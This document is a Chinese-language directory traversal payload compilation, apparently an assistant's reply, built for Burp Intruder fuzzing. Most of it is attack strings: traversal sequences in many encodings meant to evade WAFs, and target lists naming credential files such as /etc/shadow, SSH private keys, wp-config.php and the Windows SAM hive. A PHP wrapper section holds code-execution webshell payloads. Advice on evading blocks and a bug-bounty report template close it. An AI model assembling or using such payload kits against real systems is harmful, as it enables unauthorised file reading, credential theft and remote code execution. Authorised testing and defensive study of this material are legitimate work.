以下是整合 PortSwigger Labs、PayloadsAllTheThings、payload-box 及多个 Bug Bounty 研究仓库的 **Directory Traversal / Path Traversal Payload 全集**，沿用你之前 XSS 与 Open Redirect 列表的纯文本分组格式。核心来源包括 `payload-box/directory-payload-list` 的 308 条编码载荷、`PayloadsAllTheThings` 的 `deep_traversal.txt`（468 行）与 `directory_traversal.txt`（131 行），以及 WAF 绕过专项仓库。所有 `{FILE}` 在实际 Intruder 攻击时替换为 `etc/passwd`、`windows/win.ini` 等目标文件即可。

---

## 1. Basic Traversal — Depth Variations (Linux / Unix)

最基础的 `../` 深度递增，用于确认参数是否存在遍历行为并确定所需深度。

```text
../
../../
../../../
../../../../
../../../../../
../../../../../../
../../../../../../../
../../../../../../../../
../../../../../../../../../
../../../../../../../../../../
../../../../../../../../../../../
../../../../../../../../../../../../
/etc/passwd
../../../../etc/passwd
../../../../../etc/passwd
../../../../../../etc/passwd
../../../../../../../etc/passwd
../../../../../../../../etc/passwd
../../../../../../../../../etc/passwd
../../../../../../../../../../etc/passwd
../../../../../../../../../../../etc/passwd
../../../../../../../../../../../../etc/passwd
../../../../../../../../../../../../../etc/passwd
../../../../../../../../../../../../../../etc/passwd
../../../../../../../../../../../../../../../etc/passwd
```

来源：`payload-box/special-encoded.txt` 的基础深度序列、`PayloadsAllTheThings/deep_traversal.txt` 的 `../{FILE}` 模式。


## 2. Windows-Specific Traversal

Windows 解析器同时接受 `/` 和 `\`，且 `\` 在多数情况下不会在 URL 层被规范化。

```text
..\..\..\windows\win.ini
..\..\..\..\windows\win.ini
..\..\..\..\..\windows\win.ini
..\..\..\..\..\..\windows\win.ini
..\..\..\..\..\..\..\windows\win.ini
..\..\..\..\..\..\..\..\windows\win.ini
\..\WINDOWS\win.ini
\..\..\WINDOWS\win.ini
\..\..\..\WINDOWS\win.ini
\..\..\..\..\WINDOWS\win.ini
\..\..\..\..\..\WINDOWS\win.ini
..%5c..%5c..%5cwindows%5cwin.ini
..%5c..%5c..%5c..%5cwindows%5cwin.ini
..%5c..%5c..%5c..%5c..%5cwindows%5cwin.ini
..%5c..%5c..%5c..%5c..%5c..%5cwindows%5cwin.ini
..\\..\\..\\windows\\win.ini
..\\..\\..\\..\\windows\\win.ini
..\\..\\..\\..\\..\\windows\\win.ini
C:\windows\win.ini
C:\boot.ini
C:\inetpub\wwwroot\web.config
C:\xampp\php\php.ini
```

来源：`PayloadsAllTheThings/directory_traversal.txt` 的 Windows 段、`TORCH` 的 Windows 目标列表。


## 3. Mixed Slash and Separator Variations

验证逻辑可能只检查 `/` 或只检查 `\`，混合分隔符可以绕过单字符检查。

```text
..\..\..\..\..\..\windows\win.ini
..\..\..\..\..\..\..\windows\win.ini
..\/..\/..\/etc/passwd
..\/..\/..\/..\/etc/passwd
..\//..\//..\//etc/passwd
..\\..//..\\..//etc/passwd
....\/....\/etc/passwd
....\/....\/....\/etc/passwd
....\//....\//etc/passwd
..\..\..\..\..\..\..\..\..\..\windows\win.ini
```

来源：`payload-box` 的 `....\/` 与 `..\../` 模式、`TORCH` 的 `....\/....\/` 混合斜杠绕过。


## 4. Nested / Stripped Traversal (`....//`)

当服务端**只剥离一次** `../` 时，嵌套序列在剥离后重新组装为有效遍历。

```text
....//
....//....//
....//....//....//
....//....//....//....//
....//....//....//....//....//
....//....//....//....//....//....//
....//....//....//....//....//....//....//
....//....//....//....//....//....//....//....//
....\/
....\/....\/
....\/....\/....\/
....\/....\/....\/....\/
....\/....\/....\/....\/....\/
....//
....//etc/passwd
....//....//etc/passwd
....//....//....//etc/passwd
....//....//....//....//etc/passwd
....//....//....//....//....//etc/passwd
....//....//....//....//....//....//etc/passwd
```

来源：`PayloadsAllTheThings/deep_traversal.txt` 的 `....//{FILE}` 与 `....\\{FILE}` 变体、`TORCH` 的 `....//....//etc/passwd`。


## 5. Semicolon and Path Parameter Bypass (`..;/`)

分号在 Tomcat、Spring 等容器中被视为路径参数分隔符，`..;/` 可以绕过只检查 `../` 的正则。

```text
..;/
..;/..;/
..;/..;/..;/
..;/..;/..;/..;/
..;/..;/..;/..;/..;/
..;/..;/..;/..;/..;/..;/
..;/..;/..;/..;/..;/..;/..;/
..;/..;/..;/..;/..;/..;/..;/..;/
..;/etc/passwd
..;/..;/etc/passwd
..;/..;/..;/etc/passwd
..;/..;/..;/..;/etc/passwd
..;/..;/..;/..;/..;/etc/passwd
..;/..;/..;/..;/..;/..;/etc/passwd
..;/..;/..;/..;/..;/..;/..;/etc/passwd
..;/..;/..;/..;/..;/..;/..;/..;/etc/passwd
..;/../etc/passwd
..;/..;/../etc/passwd
..;/..;/..;/../etc/passwd
```

来源：`PayloadsAllTheThings/deep_traversal.txt` 的 `..;/{FILE}` 序列、`WAF bypass` 仓库的 `/..;/..;/..;/etc/passwd`。


## 6. Single URL Encoding (`%2f`, `%5c`, `%2e`)

当应用在解码**之后**做过滤，或 WAF 只检查原始字符串时，单次编码即可绕过。

```text
..%2f
..%2f..%2f
..%2f..%2f..%2f
..%2f..%2f..%2f..%2f
..%2f..%2f..%2f..%2f..%2f
..%2f..%2f..%2f..%2f..%2f..%2f
..%2f..%2f..%2f..%2f..%2f..%2f..%2f
..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f
..%2fetc%2fpasswd
..%2f..%2fetc%2fpasswd
..%2f..%2f..%2fetc%2fpasswd
..%2f..%2f..%2f..%2fetc%2fpasswd
..%2f..%2f..%2f..%2f..%2fetc%2fpasswd
..%5c
..%5c..%5c
..%5c..%5c..%5c
..%5c..%5c..%5c..%5c
..%5c..%5c..%5c..%5c..%5c
..%5c..%5c..%5c..%5c..%5c..%5c
..%5c..%5c..%5c..%5c..%5c..%5c..%5c
..%5cwindows%5cwin.ini
..%5c..%5cwindows%5cwin.ini
..%5c..%5c..%5cwindows%5cwin.ini
..%5c..%5c..%5c..%5cwindows%5cwin.ini
%2e%2e/
%2e%2e%2f
%2e%2e%2f%2e%2e%2f
%2e%2e%2f%2e%2e%2f%2e%2e%2f
%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f
%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f
%2e%2e%2fetc%2fpasswd
%2e%2e%2f%2e%2e%2fetc%2fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
%2e%2e/%2e%2e/etc/passwd
%2e%2e/%2e%2e/%2e%2e/etc/passwd
%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd
```

来源：`PayloadsAllTheThings/deep_traversal.txt` 的 `%2e%2e%2f` 与 `..%2f` 序列、`payload-box` 的 `%2e%2e/` 条目。


## 7. Double URL Encoding (`%252f`, `%252e`)

当服务端做**两次解码**，而过滤器在第一次解码后检查时，双重编码是标准绕过。PortSwigger Lab “traversal sequences stripped with superfluous URL-decode” 即针对此场景。

```text
..%252f
..%252f..%252f
..%252f..%252f..%252f
..%252f..%252f..%252f..%252f
..%252f..%252f..%252f..%252f..%252f
..%252f..%252f..%252f..%252f..%252f..%252f
..%252f..%252f..%252f..%252f..%252f..%252f..%252f
..%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252f
..%252fetc%252fpasswd
..%252f..%252fetc%252fpasswd
..%252f..%252f..%252fetc%252fpasswd
..%252f..%252f..%252f..%252fetc%252fpasswd
..%252f..%252f..%252f..%252f..%252fetc%252fpasswd
%252e%252e/
%252e%252e%252f
%252e%252e%252f%252e%252e%252f
%252e%252e%252f%252e%252e%252f%252e%252e%252f
%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f
%252e%252e%252fetc%252fpasswd
%252e%252e%252f%252e%252e%252fetc%252fpasswd
%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd
%252e%252e/%252e%252e/etc/passwd
%252e%252e/%252e%252e/%252e%252e/etc/passwd
%252e%252e%255c
%252e%252e%255c%252e%252e%255c
..%255c
..%255c..%255c
..%255c..%255c..%255c
..%255c..%255c..%255c..%255c
```

来源：`PayloadsAllTheThings/deep_traversal.txt` 的 `..%252f` 与 `%252e%252e` 序列、`payload-box` 的 `%252e%252e%252f`、PortSwigger Lab 双重解码场景。


## 8. Overlong UTF-8 Encoding

当过滤器只检查 ASCII `../`，而底层解码器接受 overlong UTF-8 时，`%c0%af`、`%c1%9c` 等可以表示 `/` 和 `\`。

```text
..%c0%af
..%c0%af..%c0%af
..%c0%af..%c0%af..%c0%af
..%c0%af..%c0%af..%c0%af..%c0%af
..%c0%af..%c0%af..%c0%af..%c0%af..%c0%af
..%c0%afetc%c0%afpasswd
..%c0%af..%c0%afetc%c0%afpasswd
..%c0%af..%c0%af..%c0%afetc%c0%afpasswd
..%c0%af..%c0%af..%c0%af..%c0%afetc%c0%afpasswd
..%c1%9c
..%c1%9c..%c1%9c
..%c1%9c..%c1%9c..%c1%9c
..%c1%9c..%c1%9c..%c1%9c..%c1%9c
..%c1%9cwindows%c1%9cwin.ini
..%c1%9c..%c1%9cwindows%c1%9cwin.ini
..%e0%80%af
..%e0%80%af..%e0%80%af
..%e0%80%af..%e0%80%af..%e0%80%af
..%e0%80%afetc%e0%80%afpasswd
..%e0%80%af..%e0%80%afetc%e0%80%afpasswd
..%f0%80%80%af
..%f0%80%80%af..%f0%80%80%af
..%f0%80%80%af..%f0%80%80%af..%f0%80%80%af
..%f0%80%80%afetc%f0%80%80%afpasswd
..%f0%80%80%af..%f0%80%80%afetc%f0%80%80%afpasswd
..%c0%2f
..%c0%2f..%c0%2f
..%c0%5c
..%c0%5c..%c0%5c
..%c1%1c
..%c1%af
..%c1%pc
..%c0%9v
..%c0%qf
..%c1%8s
```

来源：`payload-box/special-encoded.txt` 的 overlong 序列、`TORCH` 的 `%c0%af` 和 `%e0%80%af` 条目、`lonkero_scanner` 的 overlong UTF-8 生成模式。


## 9. Double-Encoded Overlong UTF-8

当过滤在第一次解码后检查，但应用之后还会再做一次解码时使用。

```text
..%25c0%25af
..%25c0%25af..%25c0%25af
..%25c0%25af..%25c0%25af..%25c0%25af
..%25c0%25afetc%25c0%25afpasswd
..%25c0%25af..%25c0%25afetc%25c0%25afpasswd
..%25c1%259c
..%25c1%259c..%25c1%259c
..%25e0%2580%25af
..%25e0%2580%25af..%25e0%2580%25af
..%25e0%2580%25afetc%25e0%2580%25afpasswd
%25c0%25af
%25c0%25af%25c0%25af
%25c0%25af%25c0%25af%25c0%25af
%25c0%25afetc%25c0%25afpasswd
%25c1%259c
%25c1%259c%25c1%259c
```

来源：`TORCH` 的 `..%25c0%25af` 条目。


## 10. Null Byte and Truncation Bypass

当应用要求文件名以特定扩展名结尾（如 `.png`），或使用 C 风格字符串处理时，`%00` 可以截断后续校验。

```text
../../etc/passwd%00
../../etc/passwd%00.png
../../etc/passwd%00.jpg
../../etc/passwd%00.gif
../../etc/passwd%00.pdf
../../etc/passwd%00.txt
..%00/
..%00/..%00/
..%00/..%00/..%00/
..%00/etc/passwd
..%00/..%00/etc/passwd
..%00/..%00/..%00/etc/passwd
..%00\..%00\
..%00\..%00\..%00\
..%00.jpg
..%00.png
..%00.gif
..%00.pdf
..%00.txt
.%00.
.%00./
.%00./.%00./
..%00/..%00/
..%0d
..%0a
..%0d/
..%0a/
..%0d%0a
..%0d%0a/
etc/passwd%00
etc/passwd%00.png
etc/passwd%00.jpg
```

来源：PortSwigger Lab “file path traversal, null byte” 的 `../../../etc/passwd%00.png`、`payload-box` 的 `..%00/` 与 `..%00.jpg` 序列。


## 11. Unicode and Alternative Slash Representations

部分解析器接受 `%u2215`、`%uff0f`、`%u2216` 等 Unicode 斜杠表示。

```text
..%u2215
..%u2215..%u2215
..%u2215..%u2215..%u2215
..%u2215etc%u2215passwd
..%u2215..%u2215etc%u2215passwd
..%uff0f
..%uff0f..%uff0f
..%uff0f..%uff0f..%uff0f
..%uff0fetc%uff0fpasswd
..%uff0f..%uff0fetc%uff0fpasswd
..%u2216
..%u2216..%u2216
..%u2216..%u2216..%u2216
..%u2216windows%u2216win.ini
..%u2216..%u2216windows%u2216win.ini
..%e0%80%ae
..%e0%80%ae..%e0%80%ae
..%e0%80%ae..%e0%80%ae..%e0%80%ae
..%e0%80%aeetc%e0%80%aepasswd
```

来源：`payload-box` 的 `%u2215`、`%uff0f`、`%u2216` 条目；`lonkero_scanner` 的 `%e0%80%ae` overlong 点表示。


## 12. Absolute Path Bypass

当应用在用户输入前拼接了基础目录，但允许绝对路径时，直接提供绝对路径可以绕过所有 `../` 检查。

```text
/etc/passwd
/etc/shadow
/etc/hosts
/etc/hostname
/etc/issue
/etc/group
/etc/resolv.conf
/etc/crontab
/etc/fstab
/etc/ssh/sshd_config
/etc/apache2/apache2.conf
/etc/nginx/nginx.conf
/etc/mysql/my.cnf
/etc/php/php.ini
/etc/php.ini
/proc/self/environ
/proc/self/cmdline
/proc/self/maps
/proc/self/status
/proc/self/fd/0
/proc/self/fd/1
/proc/self/fd/2
/proc/self/fd/3
/proc/self/fd/4
/proc/self/fd/5
/proc/self/fd/6
/proc/self/fd/7
/proc/self/fd/8
/proc/self/fd/9
/proc/self/fd/10
/root/.bash_history
/root/.ssh/id_rsa
/root/.ssh/authorized_keys
/home/user/.ssh/id_rsa
/home/user/.bash_history
/var/log/apache2/access.log
/var/log/apache2/error.log
/var/log/nginx/access.log
/var/log/nginx/error.log
/var/log/auth.log
/var/log/syslog
/var/www/html/.env
/var/www/html/config.php
/var/www/html/wp-config.php
/var/www/html/settings.py
/var/www/html/application.properties
/var/www/html/web.config
```

来源：PortSwigger Lab “absolute path bypass”、`TORCH` 的 Linux 目标文件列表、HackTricks 的 LFI 目标清单。


## 13. PHP Wrappers (LFI Context)

当遍历点最终进入 `include()` / `require()` 时，PHP 流包装器可以直接读取源码或执行代码，绕过基于路径的过滤。

```text
php://filter/convert.base64-encode/resource=index.php
php://filter/convert.base64-encode/resource=config.php
php://filter/read=string.rot13/resource=config.php
php://filter/convert.iconv.utf-8.utf-16/resource=index.php
php://filter/convert.iconv.UTF8.CSISO2022KR|...|resource=/etc/passwd
php://input
php://input + POST body: <?php system($_GET['c']); ?>
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+
data://text/plain,<?php system($_GET['c']); ?>
expect://id
zip://shell.jpg%23payload.php
phar://shell.jpg/payload.php
compress.zlib://
glob://
ssh2://
ssh2.exec://
```

来源：`TORCH` 的 PHP wrapper 清单；`php://filter/convert.base64-encode` 是读取 PHP 源码的标准方式，`data://` 和 `expect://` 用于在 `allow_url_include` 开启时直接执行代码。


## 14. WAF-Specific Bypass Techniques

**Cloudflare / Imperva / ModSecurity / AWS WAF / Azure WAF**

以下方向来自专门的 WAF 绕过仓库（800+ payload）与 `pathprobe` 的 8 种 bypass 变换。

```text
..%u2215..%u2215etc/passwd
/..;/..;/..;/etc/passwd
..;/..;/..;/..;/etc/passwd
....//....//....//....//etc/passwd
..%252f..%252f..%252f..%252fetc%252fpasswd
..%c0%af..%c0%af..%c0%af..%c0%afetc%c0%afpasswd
..%e0%80%af..%e0%80%af..%e0%80%af..%e0%80%afetc%e0%80%afpasswd
..%uff0f..%uff0f..%uff0f..%uff0fetc%uff0fpasswd
..%u2216..%u2216..%u2216..%u2216windows%u2216win.ini
..%2f..%2f..%2f..%2fetc%2fpasswd
..%5c..%5c..%5c..%5cwindows%5cwin.ini
..%c1%9c..%c1%9c..%c1%9c..%c1%9cwindows%c1%9cwin.ini
..%c0%2f..%c0%2f..%c0%2f..%c0%2fetc%c0%2fpasswd
..%c0%5c..%c0%5c..%c0%5c..%c0%5cwindows%c0%5cwin.ini
```

**变换组合**：`pathprobe` 支持 `case_variation`、`insert_null`、`path_comment`、`tab_newline`、`double_slash`、`semicolon`、`hash_bypass`、`overlong_dot` 等 8 种可组合变换。例如，分号 + 双斜杠 + 注释的组合：

```text
..;/..//etc/passwd
..;/..;//etc/passwd
..%00//etc/passwd
..%09/etc/passwd
..%0a/etc/passwd
..%0d/etc/passwd
```

来源：`DeepakGhengat/ADVANCED-DIRECTORY-TRAVERSAL-PAYLOADS` 的 800+ WAF 绕过集、`pathprobe` 的变换列表。


## 15. Real Bug Bounty / CVE-Derived Payloads

真实案例中的 payload 往往包含特定的编码层次或路径结构，直接复用可以命中同类实现缺陷。

**Nexus Repository Manager CVE-2020-17519**

```text
/jobmanager/logs/..%252f..%252f..%252f..%252f..%252f..%252fetc%252fpasswd
```

**CVE-2024-4956 (Nexus Repository Manager 3.53.0-01)**

```text
/..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd
```

**PortSwigger Lab 官方 payloads**

```text
../../../etc/passwd
..%2f..%2f..%2fetc%2fpasswd
..%252f..%252f..%252fetc%252fpasswd
../../../etc/passwd%00.png
/var/www/images/../../../etc/passwd
```

**Superfluous URL-decode 场景**

```text
..%252f..%252f..%252fetc%252fpasswd
```

来源：`PwnTraverse` 的 CVE-2020-17519 示例、PortSwigger Labs 的各个 bypass 解、Nexus CVE-2024-4956 的 exploit 记录。


## 16. Target File List (for `{FILE}` Replacement)

将第 1–12 节的 `{FILE}` 占位符替换为以下任一目标，可快速扩展为数千条 payload。

**Linux 敏感文件**

```text
etc/passwd
etc/shadow
etc/hosts
etc/hostname
etc/group
etc/resolv.conf
etc/crontab
etc/fstab
etc/ssh/sshd_config
proc/self/environ
proc/self/cmdline
proc/self/maps
proc/self/status
proc/self/fd/0
root/.bash_history
root/.ssh/id_rsa
root/.ssh/authorized_keys
home/user/.ssh/id_rsa
var/log/apache2/access.log
var/log/auth.log
var/log/syslog
var/www/html/.env
var/www/html/config.php
var/www/html/wp-config.php
var/www/html/settings.py
var/www/html/application.properties
var/www/html/web.config
```

**Windows 敏感文件**

```text
windows/win.ini
windows/system32/drivers/etc/hosts
windows/system32/config/sam
windows/system32/config/system
windows/iis/logs/
windows/debug/NetSetup.log
boot.ini
inetpub/wwwroot/web.config
xampp/php/php.ini
xampp/apache/conf/httpd.conf
```

来源：`TORCH` 的 Linux/Windows 目标列表、`PayloadsAllTheThings` 的 LFI 文件清单、`ADVANCED-DIRECTORY-TRAVERSAL-PAYLOADS` 的目标扩展。


## 17. Burp Intruder Configuration and Detection

**Load method**  
将上述所有代码块中的行保存为 `directory-traversal-500.txt`，通过 **Intruder → Payloads → Simple list → Load** 加载。若使用 `{FILE}` 占位符，可先加载遍历序列，再在 Intruder 的 “Payload processing” 中不替换，而是直接将 `{FILE}` 替换为 `etc/passwd` 后使用。

**Grep - Match rules**  
使用以下正则标记可能的成功响应：

```text
root:.*:0:0:
\[fonts\]
\[extensions\]
\[mci extensions\]
SQL syntax
error in your SQL
```

`root:.*:0:0:` 匹配 Linux `/etc/passwd`；`\[fonts\]` 匹配 Windows `win.ini`；SQL 语法错误可能意味着遍历进入了数据库配置文件。

**Response length anomaly**  
Directory traversal 成功时响应长度通常显著大于基线的 404/错误页面。在 Intruder 中按 Length 排序，优先检查最长响应。

**Community Edition 手动清单**  
PortSwigger 文档明确指出：Community Edition 需要手动添加遍历 fuzz 字符串，而 Professional 可直接使用内置的 “Fuzzing - path traversal” wordlist。

**如果第一批被拦截**  
不要反复尝试同一种编码。按以下顺序切换：直接 `../` → 单次 URL 编码 → 双重编码 → overlong UTF-8 → 分号 `..;/` → 嵌套 `....//` → 绝对路径。每切换一类，观察响应是否从 400/403 变为 200 或不同错误。


## 18. Final Report Template

**Title**  
Directory Traversal in `[parameter]` at `[endpoint]` leading to arbitrary file read

**Severity**  
`[High / Critical]` — 取决于可读取的文件（`/etc/passwd` 为 High，读取凭据或源码为 Critical）。

**Summary**  
The application uses user-controlled input from `[parameter]` to construct a filesystem path without proper canonicalization or allowlist validation. An attacker can inject traversal sequences to escape the intended directory and read arbitrary files on the server.

**Affected Asset**  
- URL: `https://[target]/[path]?[parameter]=[value]`
- Parameter: `[parameter]`
- Context: `[File read / File download / Template include / Image load]`

**Steps to Reproduce**  
1. Identify the parameter that references a file (e.g., `?file=`, `?page=`, `?filename=`).
2. Inject the bypass payload: `[payload from sections 1–15]`
3. Observe that the response contains the contents of the requested file.
4. Confirm with a known-safe target: `../../../etc/passwd` or `..\..\..\windows\win.ini`.

**Impact**  
- Read arbitrary files, including application source code, configuration files, and credentials.
- If the sink is an `include()` / `require()` function, escalate to RCE by including attacker-controlled content (log files, session files, uploads, PHP wrappers).
- Leak database credentials, API keys, SSH keys, and internal hostnames.

**Remediation**  
- Canonicalize the final path with `realpath()` and verify it is under the intended base directory.
- Use an allowlist of permitted filenames or a fixed mapping of identifiers to paths.
- Reject input containing traversal sequences, null bytes, backslashes, and encoded variants **after** full decoding.
- Do not pass user input directly to filesystem APIs or `include()` / `require()`.
- Run the application with least privilege; the web user should not be able to read `/etc/shadow` or SSH private keys.

**References**  
- PortSwigger Web Security Academy: File path traversal labs (absolute path bypass, superfluous URL-decode, null byte, validation of start of filename).
- PayloadsAllTheThings: Directory Traversal.
- HackTricks: File Inclusion and Path Traversal.
- `payload-box/directory-payload-list` — 308 encoded traversal payloads.

---

**Sources used for this wordlist**  
`payload-box/directory-payload-list`（`special-encoded.txt`，308 条）；`PayloadsAllTheThings/Directory Traversal/Intruder/deep_traversal.txt`（468 行）；`PayloadsAllTheThings/Directory Traversal/Intruder/directory_traversal.txt`（131 行）；`TORCH` LFI / Path Traversal payload 文档；`ADVANCED-DIRECTORY-TRAVERSAL-PAYLOADS`（800+ WAF 绕过集）；PortSwigger Burp 文档与 Web Security Academy Labs；`PwnTraverse` CVE 示例与 Nexus CVE 记录。
